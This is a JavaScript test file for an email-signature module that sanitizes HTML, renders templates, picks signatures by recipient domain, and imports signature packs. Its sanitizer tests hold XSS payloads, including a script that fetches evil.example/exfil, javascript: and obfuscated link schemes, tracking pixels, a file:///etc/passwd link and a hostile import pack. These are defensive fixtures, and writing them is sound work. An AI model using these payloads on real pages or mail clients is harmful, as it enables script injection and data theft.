import assert from 'node:assert/strict'
import test from 'node:test'
import {
  ALLOWED_SIGNATURE_TAGS,
  buildSignatureExportPack,
  MAX_SIGNATURE_PACK_BYTES,
  normalizeDomain,
  parseDomainList,
  parseSignatureImportPack,
  renderSignatureTemplate,
  sanitizeSignatureHtml,
  selectSignatureForCompose,
  SIGNATURE_PACK_FORMAT,
  SIGNATURE_PACK_VERSION,
  SIGNATURE_VARIABLES,
} from './signatureStudio.js'

test('sanitizeSignatureHtml allows only safe formatting tags and safe https/mailto links', () => {
  assert.deepEqual(
    ALLOWED_SIGNATURE_TAGS,
    ['p', 'br', 'strong', 'em', 'a', 'span', 'small', 'ul', 'li'],
  )

  const input = [
    '<p><strong>Ada Lovelace</strong><br /><em>Principal Engineer</em></p>',
    '<ul><li><span>guvercin</span></li><li><small>PGP verified</small></li></ul>',
    '<p><a href="https://example.com/ada?team=core&role=eng">Website</a> · ',
    '<a href="mailto:ada@example.com">Email</a></p>',
  ].join('')

  const sanitized = sanitizeSignatureHtml(input)
  assert.equal(
    sanitized,
    '<p><strong>Ada Lovelace</strong><br><em>Principal Engineer</em></p>'
      + '<ul><li><span>guvercin</span></li><li><small>PGP verified</small></li></ul>'
      + '<p><a href="https://example.com/ada?team=core&amp;role=eng">Website</a> · '
      + '<a href="mailto:ada@example.com">Email</a></p>',
  )
  // Idempotent on repeated sanitization
  assert.equal(sanitizeSignatureHtml(sanitized), sanitized)
})

test('sanitizeSignatureHtml strips scripts, styles, event handlers, tracking pixels, and remote images', () => {
  const malicious = [
    '<p onclick="alert(1)" style="background:url(https://tracker.example/bg.png)" data-track="1">',
    'Hello <strong onMouseOver="steal()">World</strong>',
    '</p>',
    '<script>fetch("https://evil.example/exfil")</script>',
    '<SCRIPT type="text/javascript">alert(2)</SCRIPT>',
    '<scr<script>ipt>alert(3)</script>',
    '<style>body{background:url(https://tracker.example/css.gif)}</style>',
    '<img src="https://tracker.example/pixel.gif" width="1" height="1" onerror="alert(4)" />',
    '<picture><source srcset="https://tracker.example/hi.webp"><img src="https://tracker.example/a.png"></picture>',
    '<iframe src="https://evil.example/frame">fallback</iframe>',
    '<svg onload="alert(5)"><circle cx="5" cy="5" r="5"/></svg>',
    '<object data="https://evil.example/x.swf">obj</object>',
    '<embed src="https://evil.example/x.swf">',
    '<!-- hidden comment -->',
  ].join('')

  const clean = sanitizeSignatureHtml(malicious)
  assert.equal(clean, '<p>Hello <strong>World</strong></p>ipt&gt;alert(3)')
  assert.ok(!clean.includes('<script'))
  assert.ok(!clean.includes('<img'))
  assert.ok(!clean.includes('<iframe'))
  assert.ok(!clean.includes('<svg'))
  assert.ok(!clean.includes('<style'))
  assert.ok(!clean.includes('onclick'))
  assert.ok(!clean.includes('onerror'))
  assert.ok(!clean.includes('onmouseover'))
  assert.ok(!clean.includes('tracker.example'))
  assert.ok(!clean.includes('evil.example'))
  assert.ok(!clean.includes('data-track'))
})

test('sanitizeSignatureHtml rejects non-https/mailto link schemes and obfuscated URLs', () => {
  const cases = [
    '<a href="javascript:alert(1)">js</a>',
    '<a href="JAVASCRIPT:alert(1)">JS</a>',
    '<a href="java&#x09;script:alert(1)">tab-js</a>',
    '<a href="&#106;avascript:alert(1)">ent-js</a>',
    '<a href="http://example.com/insecure">http</a>',
    '<a href="data:text/html,<script>alert(1)</script>">data</a>',
    '<a href="vbscript:msgbox(1)">vb</a>',
    '<a href="//example.com/proto-rel">rel</a>',
    '<a href="file:///etc/passwd">file</a>',
    '<a href="mailto:not-an-email">bad-mailto</a>',
    '<a>no-href</a>',
  ]

  for (const raw of cases) {
    const out = sanitizeSignatureHtml(raw)
    assert.ok(!out.includes('<a'), `expected anchor unwrapped for ${raw}, got ${out}`)
    assert.ok(!out.toLowerCase().includes('javascript:'))
    assert.ok(!out.toLowerCase().includes('vbscript:'))
  }

  // Preserves mailto:{{email}} template placeholder for saved templates
  assert.equal(
    sanitizeSignatureHtml('<a href="mailto:{{email}}">{{email}}</a>'),
    '<a href="mailto:{{email}}">{{email}}</a>',
  )
})

test('sanitizeSignatureHtml auto-closes unclosed tags and keeps escaped markup inert', () => {
  assert.equal(
    sanitizeSignatureHtml('<p><strong>Unclosed <em>tags'),
    '<p><strong>Unclosed <em>tags</em></strong></p>',
  )
  assert.equal(
    sanitizeSignatureHtml('<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>'),
    '<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>',
  )
  assert.equal(sanitizeSignatureHtml(null), '')
  assert.equal(sanitizeSignatureHtml(''), '')
})

test('renderSignatureTemplate expands all safe variables with HTML escaping and RFC 3676 plain-text delimiter', () => {
  assert.deepEqual(
    SIGNATURE_VARIABLES.map((v) => v.key),
    ['name', 'title', 'company', 'email', 'pgpFingerprint', 'pronouns'],
  )

  const signature = {
    html: '<p><strong>{{name}}</strong> ({{pronouns}})<br>{{title}}, {{company}}<br>'
      + '<a href="mailto:{{email}}">{{email}}</a><br><small>PGP: {{pgpFingerprint}}</small></p>',
  }

  const context = {
    name: 'Ada <O’Connor> & Co',
    title: 'Lead "Security" Architect',
    company: 'guvercin',
    email: 'ada@example.com',
    pgpFingerprint: '4F8A 91C2 E703 B6D1',
    pronouns: 'she/her',
  }

  const rendered = renderSignatureTemplate(signature, context)

  assert.equal(
    rendered.html,
    '<p><strong>Ada &lt;O’Connor&gt; &amp; Co</strong> (she/her)<br>'
      + 'Lead "Security" Architect, guvercin<br>'
      + '<a href="mailto:ada@example.com">ada@example.com</a><br>'
      + '<small>PGP: 4F8A 91C2 E703 B6D1</small></p>',
  )

  assert.ok(rendered.text.startsWith('-- \n'))
  assert.equal(
    rendered.text,
    '-- \nAda <O’Connor> & Co (she/her)\nLead "Security" Architect, guvercin\nada@example.com\nPGP: 4F8A 91C2 E703 B6D1',
  )
  assert.equal(rendered.plainText, rendered.text)
})

test('renderSignatureTemplate blocks HTML injection via variables, unknown tokens, and double-expansion', () => {
  const sig = {
    html: '<p>{{name}} · {{company}} · {{unknown}} · {{__proto__}} · <a href="{{email}}">link</a></p>',
    text: '{{name}} at {{company}} ({{pronouns}})',
  }

  const rendered = renderSignatureTemplate(sig, {
    name: '{{company}}<script>alert(1)</script>',
    company: '<b>guvercin</b>',
    email: 'javascript:alert(1)',
    unknown: 'SHOULD_NOT_EXPAND',
  })

  // No double expansion, no script execution, no javascript: href
  assert.equal(
    rendered.html,
    '<p>{{company}}&lt;script&gt;alert(1)&lt;/script&gt; · &lt;b&gt;guvercin&lt;/b&gt; · {{unknown}} · {{__proto__}} · link</p>',
  )
  assert.ok(!rendered.html.includes('<script>'))
  assert.ok(!rendered.html.includes('<a'))
  assert.equal(rendered.text, '-- \n{{company}}<script>alert(1)</script> at <b>guvercin</b> ()')

  // Does not duplicate '-- \n' if already present in plain text
  const withDelimiter = renderSignatureTemplate({ html: '', text: '-- \n{{name}}' }, { name: 'Ada' })
  assert.equal(withDelimiter.text, '-- \nAda')

  // Empty signature produces empty string, not dangling delimiter
  const empty = renderSignatureTemplate({ html: '', text: '   ' }, {})
  assert.equal(empty.html, '')
  assert.equal(empty.text, '')
})

test('selectSignatureForCompose follows strict deterministic priority: domain > account default > global default > null', () => {
  const sigGlobal = {
    id: 'sig-global',
    name: 'Global',
    accountId: null,
    recipientDomains: [],
    isGlobalDefault: true,
    isAccountDefault: false,
    skipOnReply: false,
    replySignatureId: null,
  }
  const sigAcc1 = {
    id: 'sig-acc1',
    name: 'Work Default',
    accountId: 'acc-1',
    recipientDomains: [],
    isGlobalDefault: false,
    isAccountDefault: true,
    skipOnReply: false,
    replySignatureId: 'sig-short',
  }
  const sigShort = {
    id: 'sig-short',
    name: 'Short Reply',
    accountId: 'acc-1',
    recipientDomains: [],
    isGlobalDefault: false,
    isAccountDefault: false,
    skipOnReply: false,
    replySignatureId: null,
  }
  const sigAcc2Skip = {
    id: 'sig-acc2',
    name: 'Skip On Reply Account',
    accountId: 'acc-2',
    recipientDomains: [],
    isGlobalDefault: false,
    isAccountDefault: true,
    skipOnReply: true,
    replySignatureId: 'sig-short',
  }
  const sigDomainGlobal = {
    id: 'sig-domain-global',
    name: 'Partner Global',
    accountId: null,
    recipientDomains: ['*.partner.example'],
    isGlobalDefault: false,
    isAccountDefault: false,
    skipOnReply: false,
    replySignatureId: null,
  }
  const sigDomainAcc1 = {
    id: 'sig-domain-acc1',
    name: 'Client Specific',
    accountId: 'acc-1',
    recipientDomains: ['client.example'],
    isGlobalDefault: false,
    isAccountDefault: false,
    skipOnReply: false,
    replySignatureId: null,
  }
  const sigDomainAcc2 = {
    id: 'sig-domain-acc2',
    name: 'Other Account Client',
    accountId: 'acc-2',
    recipientDomains: ['client.example'],
    isGlobalDefault: false,
    isAccountDefault: false,
    skipOnReply: false,
    replySignatureId: null,
  }

  const all = [
    sigGlobal,
    sigAcc1,
    sigShort,
    sigAcc2Skip,
    sigDomainGlobal,
    sigDomainAcc1,
    sigDomainAcc2,
  ]

  // (1) Explicit recipient-domain match overrides account default & global default
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-1',
      recipientDomains: ['alice@client.example'],
    })?.id,
    'sig-domain-acc1',
  )

  // Wildcard domain match works across subdomains
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-1',
      recipientDomains: ['mail.partner.example'],
    })?.id,
    'sig-domain-global',
  )

  // Account isolation: acc-3 must NOT match acc-1 or acc-2 domain rules, falls back to global default
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-3',
      recipientDomains: ['client.example'],
    })?.id,
    'sig-global',
  )

  // (2) Account default when no domain matches (new compose)
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-1',
      recipientDomains: ['unknown.example'],
      isReply: false,
    })?.id,
    'sig-acc1',
  )

  // (2) Account default respects replySignatureId on replies
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-1',
      recipientDomains: ['unknown.example'],
      isReply: true,
    })?.id,
    'sig-short',
  )

  // (2) Account default respects skipOnReply: returns null and does NOT fall through to global default
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-2',
      recipientDomains: ['unknown.example'],
      isReply: true,
    }),
    null,
  )

  // (3) Global default when account has no default
  assert.equal(
    selectSignatureForCompose(all, {
      accountId: 'acc-99',
      recipientDomains: ['unknown.example'],
    })?.id,
    'sig-global',
  )

  // (4) Null when nothing matches
  assert.equal(
    selectSignatureForCompose([sigAcc1], {
      accountId: 'acc-99',
      recipientDomains: ['unknown.example'],
    }),
    null,
  )
  assert.equal(selectSignatureForCompose([], { accountId: 'acc-1' }), null)
})

test('normalizeDomain and parseDomainList handle emails, wildcards, duplicates, and invalid entries', () => {
  assert.equal(normalizeDomain('Alice <ALICE@Sub.Example.COM>'), 'sub.example.com')
  assert.equal(normalizeDomain('*.Partner.Example'), '*.partner.example')
  assert.equal(normalizeDomain('not a domain'), '')
  assert.deepEqual(
    parseDomainList('Example.com, @example.com; *.partner.example\ninvalid'),
    ['example.com', '*.partner.example'],
  )
})

test('buildSignatureExportPack and parseSignatureImportPack round-trip deterministically and strip unsafe HTML on import', () => {
  const input = [
    {
      id: 'work-1',
      name: 'Work',
      html: '<p><strong>{{name}}</strong><br><a href="https://example.com">guvercin</a></p>',
      text: '{{name}} — guvercin',
      accountId: 'acc-1',
      recipientDomains: ['Example.COM', 'partner.example'],
      isAccountDefault: true,
      isGlobalDefault: false,
      skipOnReply: false,
      replySignatureId: null,
    },
  ]

  const exported1 = buildSignatureExportPack(input)
  const exported2 = buildSignatureExportPack(input)
  assert.equal(exported1, exported2)

  const parsed = parseSignatureImportPack(exported1)
  assert.equal(parsed.format, SIGNATURE_PACK_FORMAT)
  assert.equal(parsed.version, SIGNATURE_PACK_VERSION)
  assert.equal(parsed.signatures.length, 1)
  assert.deepEqual(parsed.signatures[0].recipientDomains, ['example.com', 'partner.example'])
  assert.equal(parsed.signatures[0].html, '<p><strong>{{name}}</strong><br><a href="https://example.com/">guvercin</a></p>')

  // Unsafe JSON pack crafted directly with scripts, event handlers, tracking pixel, and __proto__
  const hostileJson = JSON.stringify({
    format: SIGNATURE_PACK_FORMAT,
    version: SIGNATURE_PACK_VERSION,
    signatures: [
      {
        id: 'hostile',
        name: 'Hostile Pack',
        html: '<p onclick="evil()">Hi</p><script>steal()</script><img src="https://tracker.example/p.gif" width="1" height="1"><a href="javascript:alert(1)">bad</a>',
        text: 'Hi',
        accountId: null,
        recipientDomains: [],
        isAccountDefault: true, // ignored when accountId is null
        isGlobalDefault: true,
        skipOnReply: false,
        replySignatureId: 'hostile', // self-reference stripped
      },
    ],
  })

  const imported = parseSignatureImportPack(hostileJson)
  assert.equal(imported.signatures[0].html, '<p>Hi</p>bad')
  assert.equal(imported.signatures[0].isAccountDefault, false)
  assert.equal(imported.signatures[0].replySignatureId, null)
  assert.equal(({}).polluted, undefined)

  // Invalid packs throw TypeError
  assert.throws(() => parseSignatureImportPack('not-json'), TypeError)
  assert.throws(() => parseSignatureImportPack(JSON.stringify({ format: 'other', version: 2, signatures: [] })), TypeError)
  assert.throws(() => parseSignatureImportPack(JSON.stringify({ format: SIGNATURE_PACK_FORMAT, version: 99, signatures: [] })), TypeError)
  assert.throws(() => parseSignatureImportPack(JSON.stringify({ format: SIGNATURE_PACK_FORMAT, version: 2, signatures: [{ name: '   ' }] })), TypeError)
  assert.throws(() => parseSignatureImportPack(' '.repeat(MAX_SIGNATURE_PACK_BYTES + 1)), TypeError)
})
